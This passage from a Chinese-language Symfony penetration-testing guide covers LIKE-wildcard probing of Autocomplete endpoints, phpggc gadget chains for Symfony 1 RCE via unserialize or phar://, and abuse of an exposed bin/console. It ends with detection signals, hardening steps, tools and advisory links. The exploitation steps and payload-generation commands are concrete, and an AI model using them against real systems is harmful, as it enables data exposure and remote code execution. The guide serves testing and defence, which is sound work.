1. 确认 Autocomplete 端点可未认证访问；`security => false` 是默认配置。
2. 用普通关键词查询，记录结果与计数。
3. 用 `%` 查询，观察结果集是否异常扩大。
4. 用 `_` 在不同位置探测，结合结果或计数判断敏感属性是否命中。
5. 检查 `searchable_fields` 是否包含敏感实体属性，以及响应是否泄露匹配内容或数量。

搜索结果 oracle 的通用手法见 [IDOR](../../Other%20Helpful%20Vulnerabilities/IDOR/README.md) 中的错误响应与枚举小节；这里利用的是 LIKE 通配符语义，不需要 SQL 注入。

### 8.4.3 条件与失败场景

- Autocomplete 端点必须暴露；需要认证的端点降低了可利用性。
- `searchable_fields` 必须包含敏感属性；只搜索公开字段时暴露有限。
- 响应或结果计数必须可观察；只返回固定条数且无计数时，oracle 分辨率下降。
- 这是匹配语义问题，不会产生 SQL 错误或堆栈；不要按 SQL 注入的方式判断。
- 修复版本会转义 `\`、`%` 与 `_`；升级后同样的查询按字面量处理。

---

# 0x09 反序列化与命令执行面

## 9.1 Symfony 1 gadget 链

### 9.1.1 机制

`phpggc Symfony/RCE16 system id` 生成序列化 payload，触发 `sfNamespacedParameterHolder::unserialize`（`Serializable` 向量；CVE-2024-28861，Symfony 1.1–1.5.18）。要走 Phar 投递，加 `-p phar` 生成 Phar 文件；另一条 `Symfony/RCE12` 走 `__destruct`（Swift_KeyCache_DiskKeyCache，CVE-2024-28859，Symfony 1.3–1.5.13~17）。遗留 Symfony 1 应用中仍可能遇到这些链，检查文件上传端点与 `phar://` wrapper（参考资料 [15]）。

### 9.1.2 怎么用

`phpggc Symfony/RCE16 system id` 生成序列化 payload；把结果提交给 `unserialize()` 入口，或加 `-p phar` 生成 Phar 文件后让应用对 `phar://` 路径执行文件操作。`Symfony/RCE12` 适用于 `__destruct` 向量。PHP 反序列化与 autoload 专页（待建）；通用背景见 [Deserialization](../../User%20input/Structured%20objects/Deserialization/README.md) 的 2.3、2.4 节。

### 9.1.3 条件与失败场景

- 需要遗留 Symfony 1 代码路径与可用的 gadget 类；现代 Symfony 应用不使用这些类。
- 需要 `unserialize()` 入口，或对 `phar://` 路径的文件操作；仅上传文件不会自动执行。
- 文件上传端点必须允许 payload 落地，且后续有代码对上传文件做文件系统操作。
- Symfony 1 的版本范围：`Symfony/RCE16` 为 1.1.0–1.5.18（CVE-2024-28861）；`Symfony/RCE12` 为 1.3.0–1.5.13~17（CVE-2024-28859）。Phar 触发需要 `phar://` 文件操作；`unserialize()` 触发用序列化字符串（参考资料 [15]）。
- 防御上迁移出 Symfony 1；无法迁移时限制上传类型、避免对用户可控路径使用 `phar://`。

## 9.2 暴露的 Symfony Console

### 9.2.1 机制

如果 `bin/console` 可从 Web 侧执行（错误配置的静态映射、上传后本地执行，或直接 CLI 入口），可以先用 `about` 确认命令可用，再执行 `cache:clear --no-warmup`。随后利用缓存目录中的反序列化 gadget，或写入恶意 Twig 模板，让下一次请求执行。

### 9.2.2 怎么用

```bash
php bin/console about        # confirm it works
php bin/console cache:clear --no-warmup
```

确认 Console 可执行后，检查缓存目录是否可写、模板目录是否可写，以及应用是否会加载缓存中的容器或 Twig 模板。

### 9.2.3 条件与失败场景

- 需要能从 Web 侧执行 PHP 命令或访问 CLI 入口；php-fpm 通常不会直接提供 `bin/console`，更常见的是错误配置的静态服务、上传后执行或本地 shell。
- 需要文件系统写权限；只读部署或权限隔离会阻断后续利用。
- `cache:clear` 本身不等于 RCE；还需要可用的 gadget 或可控模板，并在下一次请求中触发。
- 应用可能因环境变量、权限或依赖缺失无法启动 Console；以 `about` 的实际输出为准。
- 防御上不要把 `bin/console` 放进 Web 根目录，限制 PHP 执行与文件写入权限。

---

# 0x0A 检测、加固与工具

## A.1 检测

| 信号 | 含义 | 采集点 |
|---|---|---|
| 对 `/_profiler`、`/_wdt`、`/app_dev.php`、`/config.php`、`/config_dev.php` 的请求 | 调试面探测或误部署 | Web 访问日志、WAF |
| 响应头 `X-Debug-Token`、`X-Debug-Token-Link`、`X-Powered-By: Symfony` | Profiler 注入或框架指纹 | 反向代理日志、响应采样 |
| 对 `/.env`、`/.git`、`/vendor/composer/installed.json`、`/vendor/phpunit/` 的请求 | 敏感文件与源码探测 | Web 访问日志 |
| `PATH_INFO` 请求头异常、`?--env=`、`/_profiler/phpinfo` | PATH_INFO 绕过、argv 注入探测 | WAF、访问日志 |
| Web 根目录出现 `tar.exe`、`cmd.exe` 等可执行文件 | Windows Process 劫持 | 文件完整性监控 |
| `bin/console` 被 Web 进程执行 | 本地命令执行面 | 进程审计、EDR |
| 错误页包含完整堆栈 | debug 未关闭 | 响应采样、错误日志 |

版本核对以 `composer.lock` / `installed.json` 为准；仅凭 `X-Powered-By` 或页面样式无法确定 patch level。对 2024–2026 的公告，要按 micro 版本逐条比对。

## A.2 加固

1. **生产环境绝不部署 debug**（`APP_ENV=dev`、`APP_DEBUG=1`）；在 Web 服务器配置中屏蔽 `/app_dev.php`、`/_profiler`、`/_wdt`。
2. 密钥存放在环境变量或 `vault/secrets.local.php`，**绝不**放在可通过文档根访问的文件中。
3. 执行补丁管理，订阅 Symfony 安全公告，至少保持 LTS 的补丁级别：5.4.x 安全修复至 2029-02、6.4 至 2027-11、7.4 至 2029-11。
4. 如果运行在 Windows 上，立即升级以缓解 CVE-2024-51736 与 CVE-2026-24739，或增加 `open_basedir` / `disable_functions` 作为纵深防御。

与具体技术对应的补充措施：

| 措施 | 对应风险 |
|---|---|
| 登录成功后重新生成 session ID，拒绝客户端预置的会话 ID | 5.3 会话固定 |
| 不需要时关闭 `register_argc_argv`，并升级到修复版本 | 6.1 argv 注入 |
| 对开放重定向入口使用严格白名单，只允许站内相对路径 | 6.2 开放重定向 |
| Autocomplete 转义 `%` / `_`，限制公开端点并排除敏感字段 | 8.4 LIKE oracle |
| 不把 `bin/console` 放进 Web 根目录，限制 PHP 执行与目录写权限 | 9.2 暴露的 Console |

## A.3 工具

- **ambionics/symfony-exploits**：secret-fragment RCE 与 debugger 路由发现。
- **phpggc**：Symfony 1 与 Symfony 2 的现成 gadget 链。
- **sf-encoder**：计算 `/_fragment` HMAC 的小型 Go 实现。

## 参考资料

- [1] [Ambionics – Symfony “secret-fragment” Remote Code Execution](https://blog.lexfo.fr/symfony-secret-fragment.html)（原 ambionics.io 链接 301 至此）
- [2] [Symfony Security Advisory – CVE-2024-51736: Command Execution Hijack on Windows Process Component](https://symfony.com/blog/cve-2024-51736-command-execution-hijack-on-windows-with-process-class)
- [3] [Symfony Blog – CVE-2025-47946: Unsanitized HTML attribute injection in UX components](https://symfony.com/blog/symfony-ux-cve-2025-47946-unsanitized-html-attribute-injection-via-componentattributes)
- [4] [Symfony Blog – CVE-2026-24739: Incorrect argument escaping under MSYS2/Git Bash](https://symfony.com/blog/cve-2026-24739-incorrect-argument-escaping-under-msys2-git-bash-on-windows-can-lead-to-destructive-file-operations)
- [5] [Symfony Blog – CVE-2025-64500: Incorrect parsing of PATH_INFO can lead to limited authorization bypass](https://symfony.com/blog/cve-2025-64500-incorrect-parsing-of-path-info-can-lead-to-limited-authorization-bypass)
- [6] [GitHub Security Advisory – CVE-2024-50340: symfony/runtime allows APP_ENV/APP_DEBUG override via crafted argv parsing](https://github.com/symfony/symfony/security/advisories/GHSA-x8vp-gf4q-mw5j)
- [7] [GitHub Security Advisory – CVE-2024-50345: symfony/http-foundation improper URI validation enables open redirect](https://github.com/symfony/symfony/security/advisories/GHSA-mrqx-rp3w-jpjp)
- [8] [Symfony Profiler documentation](https://symfony.com/doc/current/profiler.html)
- [9] [Symfony advisory: HEAD bypasses method-scoped controller checks](https://symfony.com/blog/cve-2026-45075-head-request-bypasses-methods-get-filter-in-isgranted-issignaturevalid-iscsrftokenvalid)
- [10] [Symfony advisory: LiveComponent checksum context binding](https://symfony.com/blog/cve-2026-49212-livecomponenthydrator-hmac-checksum-lacks-component-and-slot-binding)
- [11] [Symfony advisory: UX Autocomplete LIKE wildcard exposure](https://symfony.com/blog/cve-2026-49211-information-exposure-via-unescaped-like-wildcards-in-entitysearchutil)
- [12] [ProjectDiscovery Nuclei Symfony Runtime template](https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2024/CVE-2024-50340.yaml)
- [13] [CVE-2023-46733 会话固定安全公告](https://github.com/symfony/symfony/security/advisories/GHSA-m2wj-r6g3-fxfx)
- [14] [CVE-2023-46734 CodeExtension 过滤器 XSS 安全公告](https://symfony.com/blog/cve-2023-46734-potential-xss-vulnerabilities-in-codeextension-filters)
- [15] [phpggc — PHPGGC gadget 链项目](https://github.com/ambionics/phpggc)
